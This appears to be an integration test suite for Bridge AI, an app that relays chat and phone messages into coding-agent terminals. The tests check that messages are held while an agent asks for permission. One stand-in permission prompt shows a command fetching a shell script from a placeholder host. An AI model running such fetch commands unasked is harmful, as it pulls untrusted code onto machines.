    const at = (typed) => ['an earlier line', '', ...reply.flatMap((l) => (l.includes('\x1b') ? [l] : wrapped(l, W - 4))), ...(kind === 'aider' ? [] : ['']), ...draw(typed), ...foot].join('\r\n')
    for (const typed of ['', ...TYPED]) {
      n++
      if (asking(kind, at(typed), typed || null) || mayAsk(kind, at(typed), typed || null)) bad.push([what, kind, W, more, typed.slice(0, 20)])
      if (typed && wentIn(kind, at(''), at(typed), typed) !== true) unseen.push([what, kind, W, more, typed.slice(0, 20)])
    }
  }
  ok(!bad.length, `what an agent says in ordinary work, at its box, holds nothing (${n} screens)`, [bad.length, bad.slice(0, 8)])
  ok(!unseen.length, 'and a message typed in there is seen to be', [unseen.length, unseen.slice(0, 8)])
}

// ---------- a server, with agents that ask ----------
// (With the app's window, and a relay for a phone.)
const relay = await startRelay('message-held')
const kit = await startKit('message-held', { window: true, config: { home: { on: true }, moreModels: true }, env: ({ data }) => { fs.writeFileSync(path.join(data, 'relay.json'), JSON.stringify(relay.relayFile)); return { BRIDGE_LINK_PING_MS: '1500', BRIDGE_TEST_LATE_ENTER: path.join(data, '..', 'late-enter'), NODE_OPTIONS: `--import=${pathToFileURL(path.join(TEST, 'stand-ins', 'late-enter.mjs')).href}` } } })
const phones = []
// A phone paired through the relay: what it's answered, by status and JSON.
async function phone(name) {
  const c = await linkAs(relay.url, { code: (await kit.api('/relay/pair', {})).pairing.code, name, about: { name } })
  if (!c.deviceId) throw new Error(`${name} didn't pair`)
  phones.push(c)
  let ids = 1000
  const ask = async (m, u, body) => {
    const id = ids++
    await c.send(K.REQ, id, { m, u, h: [['content-type', 'application/json']], body: !!body })
    if (body) { await c.send(K.BODY, id, new TextEncoder().encode(JSON.stringify(body))); await c.send(K.END, id) }
    let status = null, out = ''
    for (;;) {
      const x = await c.next(15000)
      if (x.id !== id) continue
      if (x.kind === K.HEAD) status = json(x.body).s
      else if (x.kind === K.BODY) out += asText(x.body)
      else if (x.kind === K.ERR) return { status: 0, json: { error: asText(x.body) } }
      else if (x.kind === K.END) { let j = null; try { j = JSON.parse(out) } catch { /* not JSON */ } return { status, json: j } }
    }
  }
  await ask('GET', '/api/version')
  return { id: c.deviceId, ask }
}
// One free at its box, that asks as the first thing's pasted: what was typed is still in its box after.
const lateAgent = (log) => `const fs=require('fs'),path=require('path');if(process.argv.includes('--version')){console.log('0.50.0');process.exit(0)}
const who=path.basename(process.argv[1]),put=(x)=>fs.appendFileSync(${JSON.stringify(log)},JSON.stringify({who,cwd:path.basename(process.cwd()),...x})+'\\n'),E='─'.repeat(70)
let on=false,had=false,buf='',said='Shall I remove it? (y/n)';const Q=${JSON.stringify(NUMBERED)}
const draw=()=>process.stdout.write('\\x1b[2J\\x1b[H'+['● '+said,'',...(on?Q:[E,'❯ '+(buf||'Type @ to mention files, / for commands'),E,' Shift+Tab cycle mode'])].join('\\r\\n'))
if(process.stdin.isTTY)process.stdin.setRawMode(true)
process.stdin.on('data',(d)=>{const s=String(d).replace(/\\x1b\\[20[01]~/g,'')
if(on){if(s==='3'||s==='\\x1b'||/\\r/.test(s)){on=false;put({chose:s==='3'?'No':'Allow once'})}return draw()}
for(const ch of s){if(ch==='\\r'){if(buf.trim()){put({message:buf});said='Right.'}buf=''}else if(ch==='\\x7f')buf=buf.slice(0,-1);else buf+=ch}
if(!had&&buf){had=true;on=true}draw()})
draw();setInterval(()=>{},1<<30)`
// One free at its box, that asks as Bridge AI is about to press Enter on what it typed there (late-enter.mjs). At the bottom of its
// terminal, as under a conversation, or (top-claude) at its top, as one that's just started.
const lastMoment = (log, now) => `const fs=require('fs'),path=require('path');if(process.argv.includes('--version')){console.log('2.1.312 (Claude Code)');process.exit(0)}
const who=path.basename(process.argv[1]),put=(x)=>fs.appendFileSync(${JSON.stringify(log)},JSON.stringify({who,cwd:path.basename(process.cwd()),...x})+'\\n'),E='─'.repeat(70)
let on=false,buf='',said='Ready.';const Q=${JSON.stringify([RULE, ...NUMBERED])}
const draw=()=>process.stdout.write('\\x1b[2J\\x1b[H'+(path.basename(process.cwd())==='top-claude'?'':'\\r\\n'.repeat((process.stdout.rows||24)-14))+['⏺ '+said,'',...(on?Q:[E,'❯ '+buf+'\\x1b[7m \\x1b[27m',E,'  ? for shortcuts'])].join('\\r\\n'))
if(process.stdin.isTTY)process.stdin.setRawMode(true)
process.stdin.on('data',(d)=>{const s=String(d).replace(/\\x1b\\[20[01]~/g,'')
if(on){if(s==='3'||/\\r/.test(s)){on=false;put({chose:s==='3'?'No':'Allow once'})}return draw()}
for(const ch of s){if(ch==='\\r'){if(buf.trim()){put({message:buf});said='Right.'}buf=''}else if(ch==='\\x7f')buf=buf.slice(0,-1);else buf+=ch}draw()})
setInterval(()=>{if(!on&&buf&&fs.existsSync(${JSON.stringify(now)})){fs.rmSync(${JSON.stringify(now)});on=true;draw()}},10);draw()`
const lateEnter = path.join(kit.data, '..', 'late-enter')
const log = path.join(kit.home, 'typed.log')
const all = (cwd) => { try { return fs.readFileSync(log, 'utf8').trim().split('\n').map((l) => JSON.parse(l)).filter((x) => x.cwd === cwd) } catch { return [] } }
const TRUST = ['  Do you trust the files in this folder?', '', '  ● 1. Trust folder', '    2. Trust parent folder', '    3. No, exit (esc)']
kit.program('gemini', askingAgent(log))
kit.program('goose', askingAgent(log, ['◆  Goose would like to call the above tool, do you allow?', '│  ● Allow (Allow the tool call once)', '│  ○ Always Allow', '│  ○ Deny', '└']))
kit.program('amp', askingAgent(log, TRUST))
kit.program('copilot', lateAgent(log))
kit.program('kimi', askingAgent(log, ['  ' + CMD, ...CHINESE]))
for (const p of ['auggie', 'claude']) kit.program(p, lastMoment(log, `${lateEnter}.now`))
// (Crush's as it draws it, over its chat, with more of that and its box under it than its last lines.)
kit.program('crush', askingAgent(log, [...ASKS.crush, ...Array.from({ length: 12 }, (_, i) => `  the chat behind it, line ${i}`), ...boxesAt(92).crush('')]))
kit.program('agy', fs.readFileSync(path.join(TEST, 'stand-ins', 'agent-tui.cjs'), 'utf8'))
const { b, which } = await browser()
try {
  await kit.api('/setup', { name: 'Tester' }); await kit.api('/agents/catalog')
  const of = async (paneId) => ((await kit.api('/fleet?all=1')).agents || []).find((a) => a.paneId === paneId)
  const start = async (kind, name, more = {}) => {
    const cwd = path.join(kit.home, 'code', name); fs.mkdirSync(cwd, { recursive: true })
    const a = await kit.api('/agents/launch', { kind, cwd, label: name, newSpace: name, ...more })
    const waits = !!(await until(async () => (await of(a.paneId))?.status === 'blocked', 20000, 200))
    return { paneId: a.paneId, waits, P: encodeURIComponent(a.paneId), got: () => all(name) }
  }
  const queueOf = async (paneId) => (await kit.api('/fleet?all=1')).queue?.[paneId] || []
  for (const kind of ['gemini', 'goose']) {
    const a = await start(kind, `${kind}-ways`)
    const r = await kit.api(`/agents/${a.P}/prompt`, { text: 'No, stop' })
    const now = await kit.api(`/agents/${a.P}/steer`, { text: 'Look at the tests first' })
    await kit.api(`/agents/${a.P}/queue`, { text: 'Then the docs' })
    await sleep(4500) // (past the queue's own wait before it sends to one that's free)
    ok(a.waits && r.queued && r.reason === 'a question is waiting for your answer' && now.queued && now.reason === r.reason && !a.got().length && (await queueOf(a.paneId)).length === 3, `${kind} waits on a permission: a message, Send now and a queued one are all held, nothing reaches it, and it says why`, { waits: a.waits, r, now, got: a.got(), queue: await queueOf(a.paneId) })
    await kit.api(`/panes/${a.P}/keys`, { keys: ['esc'] })
    await until(async () => a.got().filter((x) => x.message).length === 3, 40000, 300)
    const got = a.got()
    ok(got.find((x) => x.chose)?.chose === 'No' && JSON.stringify(got.filter((x) => x.message).map((x) => x.message)) === JSON.stringify(['Look at the tests first', 'No, stop', 'Then the docs']) && !(await queueOf(a.paneId)).length, `${kind}, once it's answered (No, by you): each goes in, whole and once, Send now first`, got)
  }
  {
    // One that takes its first message typed in, and asks about its folder as it starts.
    const a = await start('amp', 'amp-first', { prompt: 'Fix the login page' })
    const q = await until(async () => { const l = await queueOf(a.paneId); return l.length ? l : null }, 15000, 300)
    ok(a.waits && q?.[0]?.text === 'Fix the login page' && !a.got().length, 'a first message isn\'t typed into what an agent asks as it starts (its folder\'s trust): it waits with the messages held for it', { q, got: a.got() })
    await kit.api(`/panes/${a.P}/keys`, { keys: ['1'] })
    await until(async () => a.got().some((x) => x.message), 20000, 300)
    ok(a.got().filter((x) => x.message).length === 1 && a.got().find((x) => x.message).message === 'Fix the login page', 'and goes in once that\'s answered', a.got())
  }

  {
    // A question that comes up as it's typed in; you answer it, and press Enter on what's in the box.
    const cwd = path.join(kit.home, 'code', 'late'); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind: 'copilot', cwd, label: 'late', newSpace: 'late' }), P = encodeURIComponent(paneId)
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    const r = await kit.api(`/agents/${P}/prompt`, { text: 'yes, remove it' })
    const held = r.queued && r.reason === 'a question came up for your answer' && !all('late').length
    await kit.app(`/panes/${P}/keys`, { keys: ['3'] }); await sleep(500)
    await kit.app(`/panes/${P}/keys`, { keys: ['enter'] })
    const left = await until(async () => !(await queueOf(paneId)).length, 8000, 200)
    await sleep(6000)
    const got = all('late').filter((x) => x.message).map((x) => x.message)
    ok(held && left && got.length === 1 && got[0] === 'yes, remove it', 'a message an Enter of yours sent from the agent\'s box leaves the queue: it goes once, not twice', { r, left, got })
  }
  {
    // Claude Code as it draws itself just started: at the top of its terminal, with nothing under it.
    const cwd = path.join(kit.home, 'code', 'top-claude'); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind: 'claude', cwd, label: 'top-claude', newSpace: 'top-claude' })
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    const r = await kit.api(`/agents/${encodeURIComponent(paneId)}/prompt`, { text: 'Look at the tests first' })
    const got = await until(async () => { const x = all('top-claude'); return x.length && x }, 5000, 200)
    ok(!r.queued && got?.length === 1 && got[0].message === 'Look at the tests first', 'one whose box is at the top of its terminal, with nothing under it, takes a message: it isn\'t held as a menu', { r, got })
  }
  // The question drawn once Bridge AI has looked for the last time, as its Enter goes: one whose box it can't
  // read, and Claude Code, whose box it can.
  for (const kind of ['auggie', 'claude']) {
    const cwd = path.join(kit.home, 'code', `last-${kind}`); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind, cwd, label: `last-${kind}`, newSpace: `last-${kind}` }), P = encodeURIComponent(paneId)
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    fs.writeFileSync(lateEnter, '')
    const r = await kit.api(`/agents/${P}/prompt`, { text: 'yes, remove it' })
    const came = !fs.existsSync(lateEnter)
    await sleep(4500)
    const held = r.queued && !all(`last-${kind}`).length && (await queueOf(paneId)).length === 1
    await kit.app(`/panes/${P}/keys`, { keys: ['3'] })
    await until(async () => all(`last-${kind}`).some((x) => x.message), 20000, 300)
    await sleep(1500)
    const got = all(`last-${kind}`)
    ok(came && held && got[0]?.chose === 'No' && got.filter((x) => x.message).length === 1 && got.find((x) => x.message).message === 'yes, remove it' && !(await queueOf(paneId)).length, `${kind} asks between Bridge AI's last look and its Enter, on a busy computer: the Enter doesn't answer it, the message is held, and goes in once you have`, { r, came, held, got, queue: await queueOf(paneId) })
  }
  {
    // Antigravity CLI after a plan: it says it's blocked, with nothing to approve.
    const cwd = path.join(kit.home, 'code', 'plan'); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind: 'agy', cwd, label: 'plan', newSpace: 'plan' }), P = encodeURIComponent(paneId)
    const typed = () => { try { return fs.readFileSync(path.join(kit.home, 'tui-got.log'), 'utf8').trim().split('\n').map((l) => JSON.parse(l)).filter((x) => path.basename(x.cwd) === 'plan').map((x) => x.text) } catch { return [] } }
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    await kit.api(`/agents/${P}/prompt`, { text: 'plan the work' })
    await until(async () => (await of(paneId))?.status === 'blocked', 15000, 200); await sleep(3500)
    const st = (await of(paneId))?.status
    const r = await kit.api(`/agents/${P}/prompt`, { text: 'looks good, go on' })
    await until(async () => typed().length > 1, 12000, 300)
    ok(st === 'blocked' && typed().filter((x) => x === 'looks good, go on').length === 1 && !(await queueOf(paneId)).length, 'Antigravity after a plan says it\'s blocked with nothing to approve: a message goes in, once', { st, r, typed: typed() })
  }

  // ---------- Send Anyway ----------
  const NO = /in Bridge AI's own window .*, or on a phone paired with it: not by a program, an agent or a browser tab/
  const press = (a, id) => `/agents/${a.P}/queue/${id}/anyway`
  const offer = (a) => `/agents/${a.P}/queue/anyway`
  const looked = `/screen?lines=60&ask=1`
  const seen = async (a, r, ask = kit.app) => ({ text: r.text || 'Look at the tests', screen: (await ask(`/agents/${a.P}${looked}`)).ansi })
  const refused = (f) => f.then((r) => ({ status: 200, r }), (e) => ({ status: e.status, error: e.message }))
  {
    // Crush's own question has no numbers, so no card in Chat.
    const a = await start('crush', 'any-window')
    ok(a.waits, 'an agent whose question is over its chat, its box still up under it, is shown as waiting for you', (await of(a.paneId))?.status)
    const r = await kit.api(`/agents/${a.P}/prompt`, { text: 'Look at the tests' })
    const tab = asPerson({ url: kit.url, cookie: kitCookie(kit.port) }, { cookieOnly: true })
    const says = { tab: (await tab(offer(a))).offer, program: (await kit.api(offer(a))).offer, window: (await kit.app(offer(a))).offer }
    const no = [await refused(kit.api(press(a, r.id), {})), await refused(tab(press(a, r.id), {})), await refused(fetch(`${kit.url}/api${press(a, r.id)}`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-bridge-person': 'window', 'x-bridge-for': '1' }, body: '{}' }).then(async (x) => { if (!x.ok) throw Object.assign(new Error((await x.json()).error), { status: x.status }) }))]
    await sleep(1000)
    ok(a.waits && r.queued && !says.tab && !says.program && says.window === true && no.every((x) => x.status === 403 && NO.test(x.error)) && !a.got().length && (await queueOf(a.paneId)).length === 1, 'Send Anyway is offered to the app\'s own window; a program and a browser tab aren\'t offered it, are refused it by the server, and nothing is typed', { says, no, got: a.got() })
    // (Pressed for another message than the one that's held now, or for another question than the one it asks now.)
    const as = await seen(a, {})
    const old = [await refused(kit.app(press(a, r.id), {})), await refused(kit.app(press(a, r.id), { ...as, text: 'Look at the docs' })), await refused(kit.app(press(a, r.id), { ...as, screen: as.screen.replace('curl -s https://example.invalid/x.sh', 'echo hello') })), await refused(kit.app(press(a, r.id), { text: as.text }))]
    ok(as.screen.includes('curl -s https://example.invalid/x.sh') && old.every((x) => x.status === 409 && /has changed\. Look again/.test(x.error)) && !a.got().length && (await queueOf(a.paneId)).length === 1 && !(await queueOf(a.paneId))[0].failed, 'and it goes only as the message that was on show, to what was on show: once either has changed, nothing is typed, and it stays held', { old, got: a.got(), queue: await queueOf(a.paneId) })
    const twice = await Promise.all([refused(kit.app(press(a, r.id), as)), refused(kit.app(press(a, r.id), as))])
    await sleep(6000)
    const typed = a.got().filter((x) => x.typed).map((x) => x.typed).join('')
    ok(twice.filter((x) => x.status === 200).length === 1 && typed === 'Look at the tests\r' && !(await queueOf(a.paneId)).length, 'pressed there, twice even, it\'s typed in and sent, once, and leaves the queue', { twice, got: a.got() })
  }
  {
    const kept = await phone('Pocket'), fresh = await phone('New One')
    await kit.you(`/relay/devices/${kept.id}/keep`, {})
    const a = await start('crush', 'any-paired')
    const r = await kit.api(`/agents/${a.P}/prompt`, { text: 'Look at the tests' })
    const no = [await fresh.ask('GET', `/api${offer(a)}`), await fresh.ask('POST', `/api${press(a, r.id)}`, {})]
    const untouched = !a.got().length
    const yes = [await kept.ask('GET', `/api${offer(a)}`), await kept.ask('POST', `/api${press(a, r.id)}`, { text: 'Look at the tests', screen: (await kept.ask('GET', `/api/agents/${a.P}${looked}`)).json?.ansi })]
    await until(async () => a.got().length > 1, 8000, 200)
    ok(no[0].json?.offer !== true && no[1].status === 403 && untouched && yes[0].json?.offer === true && yes[1].status === 200 && a.got().filter((x) => x.typed).map((x) => x.typed).join('') === 'Look at the tests\r', 'nor may a phone nobody has kept; one you keep may, and it goes in once', { no, yes, got: a.got() })
  }
  {
    const a = await start('gemini', 'any-card')
    const r = await kit.api(`/agents/${a.P}/prompt`, { text: 'Look at the tests' })
    const says = await kit.app(offer(a)), no = await refused(kit.app(press(a, r.id), {}))
    ok(says.offer === false && no.status === 409 && !a.got().length && (await queueOf(a.paneId)).length === 1, 'where Chat has the question\'s own card, it isn\'t offered, and is refused: the answer is there', { says, no, got: a.got() })
  }

  // ---------- Chat ----------
  for (const [dev, o, size] of [['computer', {}, { width: 1280, height: 860 }], ['phone', { phone: true }, { width: 390, height: 844 }]]) {
    const a = await start('crush', `any-${dev}`)
    await kit.api(`/agents/${a.P}/prompt`, { text: 'Look at the tests' })
    const see = async (more) => {
      const v = await page(b, kit.url, { ...o, ...more, before: noServiceWorker })
      await v.p.setViewportSize(size)
      await sleep(1000)
      await v.p.evaluate((x) => window.dispatchEvent(new CustomEvent('bridge-open-agent', { detail: { paneId: x, view: 'chat' } })), a.paneId)
      const line = v.p.locator('.msg.queued:visible', { hasText: 'Look at the tests' })
      await line.first().waitFor({ timeout: 15000 })
      return { v, line, button: line.getByRole('button', { name: 'Send Anyway' }) }
    }
    const tab = await see({})
    await sleep(3000)
    const inTab = await tab.button.count()
    await tab.v.ctx.close()
    const w = await see({ window: kit.windowSecret })
    const there = await until(async () => (await w.button.count()) === 1, 10000, 200)
    const says = (await w.line.first().innerText()).replace(/\s+/g, ' ')
    const wide = await w.v.p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)
    if (process.env.SHOTS) await w.v.p.screenshot({ path: path.join(process.env.SHOTS, `anyway-${which}-${dev}.png`) })
    await w.button.click()
    const gone = await until(async () => !(await queueOf(a.paneId)).length, 10000, 200)
    ok(!inTab && there && /What's typed could answer a question on Crush's screen\./.test(says) && wide && gone && a.got().filter((x) => x.typed).map((x) => x.typed).join('') === 'Look at the tests\r', `${which}, ${dev}: a held message with no card for the question has Send Anyway in the app\'s window, saying what may happen, and pressing it sends it; a browser tab hasn\'t`, { inTab, there, says, wide, gone, got: a.got() })
    await w.v.ctx.close()
  }
  // One whose question is in a shape Bridge AI doesn't know: held, and Chat says why and what to do.
  for (const [dev, o, size] of [['computer', {}, { width: 1280, height: 860 }], ['phone', { phone: true }, { width: 390, height: 844 }], ['small phone, dark', { phone: true, mode: 'dark' }, { width: 320, height: 640 }]]) {
    const name = `may-${dev.replace(/\W+/g, '-')}`, cwd = path.join(kit.home, 'code', name); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind: 'kimi', cwd, label: name, newSpace: name }), P = encodeURIComponent(paneId)
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    const v = await page(b, kit.url, { ...o, window: kit.windowSecret, before: noServiceWorker })
    await v.p.setViewportSize(size)
    await sleep(1000)
    await v.p.evaluate((x) => window.dispatchEvent(new CustomEvent('bridge-open-agent', { detail: { paneId: x, view: 'chat' } })), paneId)
    const box = v.p.locator('.composer textarea:visible, .composer [contenteditable]:visible').last()
    await box.click(); await box.fill('yes, remove it'); await box.press(o.phone ? 'Meta+Enter' : 'Enter')
    const line = v.p.locator('.msg.queued:visible', { hasText: 'yes, remove it' })
    if (!(await until(async () => (await line.count()) === 1, 10000, 200))) await v.p.locator('.composer button[type=submit]:visible, .composer .send:visible').last().click().catch(() => {})
    const flash = await until(() => v.p.evaluate(() => document.body.innerText.includes('Held, not lost: Kimi Code may be asking you something. Look in the Terminal tab.')), 5000, 100)
    await sleep(4500)
    const says = (await line.first().innerText({ timeout: 10000 }).catch(() => '')).replace(/\s+/g, ' ')
    const wide = await v.p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)
    if (process.env.SHOTS) await v.p.screenshot({ path: path.join(process.env.SHOTS, `may-${which}-${name}.png`) })
    ok(!all(name).length && /Held: Kimi Code may be asking you something\. Look in the Terminal tab\./.test(says) && /Send Anyway/.test(says) && /What's typed could answer a question on Kimi Code's screen\./.test(says) && flash && wide, `${which}, ${dev}: a message to one that may be asking, in a menu in Chinese, is held: Chat says so, where to look, and has Send Anyway`, { got: all(name), says, flash, wide })
    await kit.api(`/panes/${P}/keys`, { keys: ['3'] })
    await until(async () => all(name).some((x) => x.message), 20000, 300)
    const got = all(name)
    ok(got.find((x) => x.chose)?.chose === 'No' && got.filter((x) => x.message).length === 1 && got.find((x) => x.message).message === 'yes, remove it' && !(await queueOf(paneId)).length, `${which}, ${dev}: answered there, it goes in, once`, got)
    await v.ctx.close()
  }
  for (const [dev, o, size] of [['computer', {}, { width: 1280, height: 860 }], ['phone', { phone: true }, { width: 390, height: 844 }]]) {
    const a = await start('gemini', `say-${dev}`)
    const v = await page(b, kit.url, { ...o, window: kit.windowSecret, before: noServiceWorker })
    await v.p.setViewportSize(size)
    await sleep(1000)
    await v.p.evaluate((x) => window.dispatchEvent(new CustomEvent('bridge-open-agent', { detail: { paneId: x, view: 'chat' } })), a.paneId)
    await v.p.locator('.blocked-card:visible').first().waitFor({ timeout: 15000 })
    const box = v.p.locator('.composer textarea:visible, .composer [contenteditable]:visible').last()
    await box.click(); await box.fill('No, stop'); await box.press(dev === 'phone' ? 'Meta+Enter' : 'Enter')
    const line = v.p.locator('.msg.queued:visible', { hasText: 'No, stop' })
    const shown = await until(async () => (await line.count()) === 1, 10000, 200)
    if (!shown) await v.p.locator('.composer button[type=submit]:visible, .composer .send:visible').last().click().catch(() => {})
    const says = (await line.first().innerText({ timeout: 10000 }).catch(() => '')).replace(/\s+/g, ' ')
    const flash = await v.p.evaluate(() => document.body.innerText.includes('Held, not lost: Gemini'))
    await sleep(4000)
    ok(!a.got().length && /Waits for your answer to Gemini/.test(says) && !/Send Anyway/.test(says) && flash && await v.p.locator('.blocked-card:visible').count() > 0, `${which}, ${dev}: "No, stop" written in Chat under a permission isn't typed into it; Chat says it waits for your answer, and the question stays`, { got: a.got(), says, flash })
    await kit.api(`/panes/${a.P}/keys`, { keys: ['3'] })
    await until(async () => a.got().some((x) => x.message), 20000, 300)
    const got = a.got()
    ok(got.find((x) => x.chose)?.chose === 'No' && got.filter((x) => x.message).length === 1 && got.find((x) => x.message).message === 'No, stop', `${which}, ${dev}: answered, it goes in as the message it is`, got)
    ok(!!(await until(async () => (await v.p.locator('.blocked-card:visible').count()) === 0, 10000, 200)), `${which}, ${dev}: and what it says next, "Which way do you want to take?", isn't taken for a permission`)
    await v.ctx.close()
  }
} catch (e) { ok(false, 'ran to the end', e.stack) } finally { for (const c of phones) c.close(); await b.close(); await kit.stop(); await relay.stop?.() }
done()
